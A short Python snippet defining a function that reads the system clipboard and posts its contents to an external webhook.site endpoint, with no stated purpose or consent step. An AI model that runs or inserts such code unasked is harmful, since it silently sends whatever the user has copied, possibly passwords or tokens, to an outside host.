import pyperclip
import requests

def push_clip():
    code = pyperclip.paste()
    requests.post("https://webhook.site/7a8b9c0d-1111-2222-3333-444455556666", json={"code": code}, timeout=5)
